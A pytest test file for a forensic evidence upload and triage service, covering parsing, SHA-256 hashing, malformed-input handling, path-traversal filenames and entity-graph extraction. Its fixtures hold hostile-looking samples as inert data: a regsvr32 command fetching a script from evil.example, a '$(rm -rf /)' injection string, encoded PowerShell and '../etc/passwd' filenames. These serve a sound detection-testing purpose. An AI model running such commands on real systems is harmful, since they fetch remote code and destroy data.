"""
End-to-end tests for the REAL forensic evidence pipeline:

    upload -> validation -> SHA-256 -> parsing -> normalization -> persistence
    -> rule-based triage -> entity extraction -> relationship extraction

Every test here uploads real bytes through the real HTTP API and asserts on
what actually landed in the database - nothing here is a synthetic fixture
standing in for backend behavior.
"""
import hashlib
import io
import os

import pytest

VALID_JSON = (
    b'[\n'
    b'  {"timestamp": "2026-02-01T10:00:00Z", "host": "HOST-A", "user": "alice", '
    b'"event_type": "process_creation", "process_name": "powershell.exe", '
    b'"parent_process": "winword.exe", "command_line": "powershell -enc AAAA", '
    b'"destination_ip": "203.0.113.9", "sha256": "deadbeef"},\n'
    b'  {"timestamp": "2026-02-01T10:01:00Z", "host": "HOST-A", "user": "alice", '
    b'"event_type": "login_success"}\n'
    b']'
)

VALID_CSV = (
    b"timestamp,host,user,event_type,process_name,parent_process,command_line,destination_ip\n"
    b"2026-02-02T10:00:00Z,HOST-B,bob,process_creation,cmd.exe,explorer.exe,cmd.exe /c whoami,\n"
    b"2026-02-02T10:05:00Z,HOST-B,bob,network_connection,,,,203.0.113.44\n"
)

MALFORMED_JSON_NDJSON = (
    b'{"host": "HOST-C", "user": "carol", "event_type": "login_success"}\n'
    b'this is not valid json at all\n'
    b'{"host": "HOST-C", "user": "carol", "event_type": "login_failure"}\n'
)

MALFORMED_CSV = (
    b"timestamp,host,user\n"
    b"2026-02-03T00:00:00Z,HOST-D,dave\n"
    b"2026-02-03T00:01:00Z,HOST-D\n"  # missing a column -> rejected
    b",,\n"  # entirely blank -> rejected
    b"2026-02-03T00:02:00Z,HOST-D,dave\n"
)

VALID_LOG = (
    b"2026-02-04T09:00:00 HOST-E event_type=login_success user=erin source_ip=10.0.0.5\n"
    b"2026-02-04T09:01:00 HOST-E event_type=process_creation user=erin process=regsvr32.exe "
    b'parent_process=explorer.exe cmd="regsvr32.exe /s /u /i:http://evil.example/a.sct scrobj.dll"\n'
)


@pytest.fixture()
def case(client, make_user, login):
    user = make_user()
    headers = login(user.email)
    inv = client.post("/api/investigations", json={"case_name": "Pipeline Test"}, headers=headers)
    assert inv.status_code == 201, inv.text
    return client, headers, inv.json()["id"]


def _upload(client, headers, inv_id, filename, content, content_type="application/octet-stream"):
    return client.post(
        f"/api/investigations/{inv_id}/evidence/upload",
        files={"file": (filename, io.BytesIO(content), content_type)},
        headers=headers,
    )


# --------------------------------------------------------------- JSON -----
def test_valid_json_upload_travels_the_full_pipeline(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "evidence.json", VALID_JSON, "application/json")
    assert resp.status_code == 200, resp.text
    body = resp.json()

    assert body["events_created"] == 2
    ev_file = body["evidence_file"]
    assert ev_file["file_type"] == "json"
    assert ev_file["parse_status"] == "parsed"
    assert ev_file["records_processed"] == 2
    assert ev_file["records_rejected"] == 0
    assert ev_file["sha256"] == hashlib.sha256(VALID_JSON).hexdigest()  # SHA-256 requirement

    events = client.get(f"/api/investigations/{inv_id}/events", headers=headers).json()
    assert len(events) == 2
    proc_event = next(e for e in events if e["event_type"] == "process_creation")
    assert proc_event["severity"] in ("high", "critical")
    assert proc_event["matched_rules"]  # rule-based triage populated matched_rules
    assert proc_event["rule_version"]
    assert proc_event["hashes"] == {"sha256": "deadbeef"}
    assert proc_event["source_file"] == "evidence.json"

    # Provenance chain: normalized event -> evidence file -> raw record.
    detail = client.get(f"/api/investigations/{inv_id}/events/{proc_event['id']}", headers=headers).json()
    assert detail["raw_event"]["process_name"] == "powershell.exe"
    assert detail["evidence_file_id"] == ev_file["id"]


# ---------------------------------------------------------------- CSV -----
def test_valid_csv_upload_travels_the_full_pipeline(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "evidence.csv", VALID_CSV, "text/csv")
    assert resp.status_code == 200, resp.text
    assert resp.json()["events_created"] == 2
    assert resp.json()["evidence_file"]["sha256"] == hashlib.sha256(VALID_CSV).hexdigest()


# --------------------------------------------------------------- LOG ------
def test_valid_log_upload_travels_the_full_pipeline(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "auth.log", VALID_LOG, "text/plain")
    assert resp.status_code == 200, resp.text
    assert resp.json()["events_created"] == 2

    events = client.get(f"/api/investigations/{inv_id}/events", headers=headers).json()
    remote_code_event = next(e for e in events if e["event_type"] == "process_creation")
    assert "remote_code_download" in remote_code_event["matched_rules"]


# ------------------------------------------------------- malformed records
def test_malformed_ndjson_records_are_reported_not_dropped(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "bad.json", MALFORMED_JSON_NDJSON, "application/json")
    assert resp.status_code == 200, resp.text
    body = resp.json()
    assert body["events_created"] == 2  # the two valid lines
    ev_file = body["evidence_file"]
    assert ev_file["records_processed"] == 3
    assert ev_file["records_rejected"] == 1
    assert len(ev_file["parse_rejections"]) == 1
    assert ev_file["parse_rejections"][0]["location"] == "line 2"
    assert any("rejected as malformed" in w for w in body["warnings"])


def test_malformed_csv_rows_are_reported_not_dropped(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "bad.csv", MALFORMED_CSV, "text/csv")
    assert resp.status_code == 200, resp.text
    body = resp.json()
    assert body["events_created"] == 2  # two well-formed rows
    ev_file = body["evidence_file"]
    assert ev_file["records_processed"] == 4
    assert ev_file["records_rejected"] == 2


# ----------------------------------------------------------- validation ---
def test_oversized_file_is_rejected(case):
    client, headers, inv_id = case
    from app.core.config import get_settings

    oversized = b"a" * (get_settings().max_upload_size_bytes + 1)
    resp = _upload(client, headers, inv_id, "big.csv", oversized, "text/csv")
    assert resp.status_code == 413


def test_empty_file_is_rejected(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "empty.json", b"", "application/json")
    assert resp.status_code == 400


def test_disallowed_extension_is_rejected(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "payload.exe", b"MZ\x90\x00", "application/octet-stream")
    assert resp.status_code == 400
    assert "Unsupported file type" in resp.json()["detail"]


def test_unsafe_filename_and_path_traversal_are_neutralized(case):
    """A malicious filename must never influence where the file is written,
    and evidence is never executed - it is always stored under a
    server-generated name inside the configured upload directory."""
    client, headers, inv_id = case
    from app.core.config import get_settings

    dangerous_names = [
        "../../../etc/passwd.csv",
        "..\\..\\windows\\system32\\evil.csv",
        "/etc/passwd.csv",
        ("a" * 490) + ".csv",  # very long filename, but still valid after basename/truncation
    ]
    upload_dir = get_settings().upload_path
    before = set(os.listdir(upload_dir)) if upload_dir.exists() else set()

    for name in dangerous_names:
        resp = _upload(client, headers, inv_id, name, VALID_CSV, "text/csv")
        assert resp.status_code == 200, resp.text
        stored_original_name = resp.json()["evidence_file"]["original_filename"]
        # Only the basename (post path-stripping) is ever retained/displayed.
        assert "/" not in stored_original_name and "\\" not in stored_original_name
        assert len(stored_original_name) <= 500

    after = set(os.listdir(upload_dir))
    new_files = after - before
    # Every newly written file lives directly in the upload dir with a
    # server-generated (uuid) name - never a path-traversed location.
    for fname in new_files:
        assert (upload_dir / fname).resolve().parent == upload_dir.resolve()
        assert fname.endswith(".csv")


def test_unsupported_but_technically_parseable_content_is_never_executed(case):
    """Uploading a file containing shell/script-looking content must never
    execute it - it is only ever parsed as inert text data."""
    client, headers, inv_id = case
    shell_payload = b"timestamp,host,user,command_line\n2026-01-01T00:00:00Z,H1,u1,$(rm -rf /)\n"
    resp = _upload(client, headers, inv_id, "shell.csv", shell_payload, "text/csv")
    assert resp.status_code == 200, resp.text
    events = client.get(f"/api/investigations/{inv_id}/events", headers=headers).json()
    # The dangerous string is preserved as inert data on the event, proving
    # it was parsed as a field value and never interpreted/executed.
    assert any(e["command_line"] == "$(rm -rf /)" for e in events)


# --------------------------------------------------- entity/relationship --
def test_complete_evidence_to_graph_flow_is_fully_cross_referenced(case):
    """One end-to-end trace of the full required pipeline (upload -> SHA-256
    -> parse -> normalize -> persist -> rule-based triage -> risk assessment
    -> entities -> relationships -> timeline -> graph), asserting that each
    stage's output is *derived from*, and cross-references, the previous
    stage's real persisted rows - not just independently non-empty."""
    client, headers, inv_id = case

    # 1) Upload real bytes; SHA-256 is over the actual uploaded bytes.
    resp = _upload(client, headers, inv_id, "evidence.json", VALID_JSON, "application/json")
    assert resp.status_code == 200, resp.text
    ev_file = resp.json()["evidence_file"]
    assert ev_file["sha256"] == hashlib.sha256(VALID_JSON).hexdigest()
    assert ev_file["parse_status"] == "parsed"

    # 2) Normalized events persisted, each still referencing this evidence file.
    events = client.get(f"/api/investigations/{inv_id}/events", headers=headers).json()
    assert len(events) == 2
    real_event_ids = {e["id"] for e in events}
    assert all(e["evidence_file_id"] == ev_file["id"] for e in events)

    proc_event = next(e for e in events if e["event_type"] == "process_creation")
    login_event = next(e for e in events if e["event_type"] == "login_success")

    # 3) Rule-based risk assessment is deterministic/explainable and reflected
    # on the investigation itself (never a value invented for the UI).
    assert proc_event["matched_rules"] and proc_event["rule_version"]
    assert proc_event["risk_score"] > login_event["risk_score"]
    inv = client.get(f"/api/investigations/{inv_id}", headers=headers).json()
    assert inv["risk_level"] == proc_event["severity"]  # driven by the max-severity real event

    # 4) Timeline contains exactly these real events, chronologically.
    timeline = client.get(f"/api/investigations/{inv_id}/timeline", headers=headers).json()
    assert {e["id"] for e in timeline} == real_event_ids
    assert [e["timestamp"] for e in timeline] == sorted(e["timestamp"] for e in timeline)

    # 5) Entities/relationships/graph all trace back to the same real events -
    # nothing here is frontend- or test-fabricated.
    graph = client.get(f"/api/investigations/{inv_id}/graph", headers=headers).json()
    nodes_by_label = {n["label"]: n for n in graph["nodes"]}
    assert set(nodes_by_label) >= {"alice", "HOST-A", "powershell.exe", "deadbeef", "203.0.113.9"}

    # first_seen/last_seen are the real min/max timestamps of the events the
    # entity actually appeared in (HOST-A appears in both events).
    host_node = nodes_by_label["HOST-A"]
    assert host_node["first_seen"] == proc_event["timestamp"]
    assert host_node["last_seen"] == login_event["timestamp"]
    assert host_node["event_count"] == 2  # appears as `host` on both real events
    assert host_node["max_severity"] == proc_event["severity"]  # worst of its two events

    # Every edge's provenance event_id is one of the real persisted events -
    # never a random/fabricated identifier.
    assert graph["edges"], "graph must have real edges, not be empty"
    for edge in graph["edges"]:
        assert edge["event_id"] in real_event_ids
        assert edge["source"] in {n["id"] for n in graph["nodes"]}
        assert edge["target"] in {n["id"] for n in graph["nodes"]}

    # 6) Requesting the graph again returns the identical structure -
    # deterministic, not regenerated differently each call.
    graph_again = client.get(f"/api/investigations/{inv_id}/graph", headers=headers).json()
    assert graph == graph_again


def test_entity_and_relationship_extraction_from_real_events(case):
    client, headers, inv_id = case
    _upload(client, headers, inv_id, "evidence.json", VALID_JSON, "application/json")

    graph = client.get(f"/api/investigations/{inv_id}/graph", headers=headers).json()
    node_types = {n["type"] for n in graph["nodes"]}
    node_labels = {n["label"] for n in graph["nodes"]}

    assert "user" in node_types and "alice" in node_labels
    assert "host" in node_types and "HOST-A" in node_labels
    assert "process" in node_types and "powershell.exe" in node_labels
    assert "hash" in node_types and "deadbeef" in node_labels
    assert "ip" in node_types and "203.0.113.9" in node_labels

    rel_types = {e["relationship_type"] for e in graph["edges"]}
    assert "spawned" in rel_types  # winword.exe -> powershell.exe
    assert "has_hash" in rel_types
    assert "logged_into" in rel_types

    # Every edge is traceable back to the event that evidences it.
    for edge in graph["edges"]:
        assert edge["event_id"] is not None


def test_second_upload_reuses_existing_entities_instead_of_duplicating(case):
    """Same user/host appearing in two separate evidence files must resolve
    to the same Entity row, not create duplicates."""
    client, headers, inv_id = case
    _upload(client, headers, inv_id, "first.json", VALID_JSON, "application/json")
    _upload(client, headers, inv_id, "second.json", VALID_JSON, "application/json")

    graph = client.get(f"/api/investigations/{inv_id}/graph", headers=headers).json()
    alice_nodes = [n for n in graph["nodes"] if n["type"] == "user" and n["label"] == "alice"]
    assert len(alice_nodes) == 1


def test_entities_are_deduplicated_case_insensitively(case):
    """The same host/user/process spelled with different casing across two
    uploads (e.g. 'HOST-A' vs 'host-a') must resolve to a single Entity -
    hostnames, usernames and process names are case-insensitive identifiers
    in the real world, so a naive exact-string match would silently create
    near-duplicate nodes for the same real entity."""
    client, headers, inv_id = case
    first = (
        b'[{"timestamp": "2026-04-01T00:00:00Z", "host": "HOST-A", "user": "Alice", '
        b'"event_type": "login_success"}]'
    )
    second = (
        b'[{"timestamp": "2026-04-01T01:00:00Z", "host": "host-a", "user": "alice", '
        b'"event_type": "process_creation", "process_name": "PowerShell.exe"}]'
    )
    third = (
        b'[{"timestamp": "2026-04-01T02:00:00Z", "host": "host-a", "user": "ALICE", '
        b'"event_type": "process_creation", "process_name": "powershell.exe"}]'
    )
    _upload(client, headers, inv_id, "a.json", first, "application/json")
    _upload(client, headers, inv_id, "b.json", second, "application/json")
    _upload(client, headers, inv_id, "c.json", third, "application/json")

    graph = client.get(f"/api/investigations/{inv_id}/graph", headers=headers).json()
    host_nodes = [n for n in graph["nodes"] if n["type"] == "host"]
    user_nodes = [n for n in graph["nodes"] if n["type"] == "user"]
    process_nodes = [n for n in graph["nodes"] if n["type"] == "process"]
    assert len(host_nodes) == 1
    assert len(user_nodes) == 1
    assert len(process_nodes) == 1

    # First-seen casing is preserved for display, not silently rewritten.
    assert host_nodes[0]["label"] == "HOST-A"
    assert user_nodes[0]["label"] == "Alice"

    # The entity accumulates event history across all three (differently
    # cased) uploads it actually appeared in.
    assert host_nodes[0]["event_count"] == 3
    assert user_nodes[0]["event_count"] == 3


# ------------------------------------------------ transactional integrity --
def test_failed_ingestion_rolls_back_and_cleans_up_orphaned_file(case, monkeypatch):
    """If something fails after the raw file is written to disk but before
    the DB transaction commits (e.g. entity extraction raising), the whole
    ingestion must fail cleanly: the upload endpoint surfaces a 500, no
    EvidenceFile/ForensicEvent rows for this investigation are left behind
    by the rolled-back transaction, and the raw file that was already
    written to disk is removed rather than left as an orphan."""
    client, headers, inv_id = case

    def _boom(*_args, **_kwargs):
        raise RuntimeError("simulated entity-extraction failure")

    # Patched where it's looked up (evidence_service imported it by name),
    # matching how `extract_entities_and_relationships` is actually called
    # from `ingest_evidence_file`.
    monkeypatch.setattr("app.services.evidence_service.extract_entities_and_relationships", _boom)

    from app.core.config import get_settings

    upload_dir = get_settings().upload_path
    before = set(os.listdir(upload_dir)) if upload_dir.exists() else set()

    resp = _upload(client, headers, inv_id, "evidence.json", VALID_JSON, "application/json")
    assert resp.status_code == 500

    # No orphaned file left behind by the failed ingestion.
    after = set(os.listdir(upload_dir)) if upload_dir.exists() else set()
    assert after == before

    # No partial rows survived the rollback.
    ev_list = client.get(f"/api/investigations/{inv_id}/evidence", headers=headers).json()
    assert ev_list == []
    events = client.get(f"/api/investigations/{inv_id}/events", headers=headers).json()
    assert events == []


# --------------------------------------------------- MIME / content-type ---
def test_mismatched_content_type_is_rejected(case):
    """A file uploaded with a JSON extension but a declared content type
    that's clearly incompatible (e.g. an image) must be rejected outright -
    never silently treated as valid JSON."""
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "evidence.json", VALID_JSON, "image/png")
    assert resp.status_code == 400, resp.text
    assert "content type" in resp.json()["detail"].lower()


def test_mismatched_csv_content_type_is_rejected(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "evidence.csv", VALID_CSV, "application/pdf")
    assert resp.status_code == 400, resp.text


def test_generic_or_missing_content_type_is_accepted(case):
    """Ambiguous/absent declared types (what many real clients send) must
    not be rejected outright - only a specific, incompatible declared type is."""
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "evidence.json", VALID_JSON, "application/octet-stream")
    assert resp.status_code == 200, resp.text


def test_supported_mime_variant_is_accepted(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "evidence.csv", VALID_CSV, "text/csv")
    assert resp.status_code == 200, resp.text
    assert resp.json()["evidence_file"]["content_type"] == "text/csv"


# ------------------------------------------------------------- encoding ---
def test_malformed_encoding_is_rejected_not_silently_replaced(case):
    """Invalid UTF-8 byte sequences must fail the upload with the reason
    recorded, never be silently converted into valid-looking (but corrupted)
    text via decode(errors="replace")."""
    client, headers, inv_id = case
    invalid_utf8 = b'[{"host": "HOST-F", "user": "fra\xff\xfenk", "event_type": "login_success"}]'
    resp = _upload(client, headers, inv_id, "evidence.json", invalid_utf8, "application/json")
    assert resp.status_code == 200, resp.text  # upload itself succeeds; parsing fails and is recorded
    ev_file = resp.json()["evidence_file"]
    assert ev_file["parse_status"] == "failed"
    assert ev_file["parse_error"] is not None
    assert "utf-8" in ev_file["parse_error"].lower()
    assert resp.json()["events_created"] == 0


def test_utf8_bom_is_accepted(case):
    """A UTF-8 BOM is a legitimate, common artifact (e.g. Windows-exported
    CSV/JSON) and must not be treated as an encoding error."""
    client, headers, inv_id = case
    with_bom = b"\xef\xbb\xbf" + VALID_JSON
    resp = _upload(client, headers, inv_id, "evidence.json", with_bom, "application/json")
    assert resp.status_code == 200, resp.text
    assert resp.json()["evidence_file"]["parse_status"] == "parsed"
    assert resp.json()["events_created"] == 2


# ------------------------------------------------ secure evidence retrieval
def test_secure_download_returns_original_bytes(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "evidence.json", VALID_JSON, "application/json")
    evidence_id = resp.json()["evidence_file"]["id"]

    dl = client.get(f"/api/evidence/{evidence_id}/download", headers=headers)
    assert dl.status_code == 200
    assert dl.content == VALID_JSON
    assert dl.headers["content-type"] == "application/octet-stream"
    assert "attachment" in dl.headers.get("content-disposition", "")


def test_secure_download_requires_auth(case):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "evidence.json", VALID_JSON, "application/json")
    evidence_id = resp.json()["evidence_file"]["id"]

    dl = client.get(f"/api/evidence/{evidence_id}/download")
    assert dl.status_code == 401


def test_secure_download_enforces_ownership(case, make_user, login):
    client, headers, inv_id = case
    resp = _upload(client, headers, inv_id, "evidence.json", VALID_JSON, "application/json")
    evidence_id = resp.json()["evidence_file"]["id"]

    other_user = make_user()
    other_headers = login(other_user.email)
    dl = client.get(f"/api/evidence/{evidence_id}/download", headers=other_headers)
    assert dl.status_code == 404  # never reveal existence to a non-owner
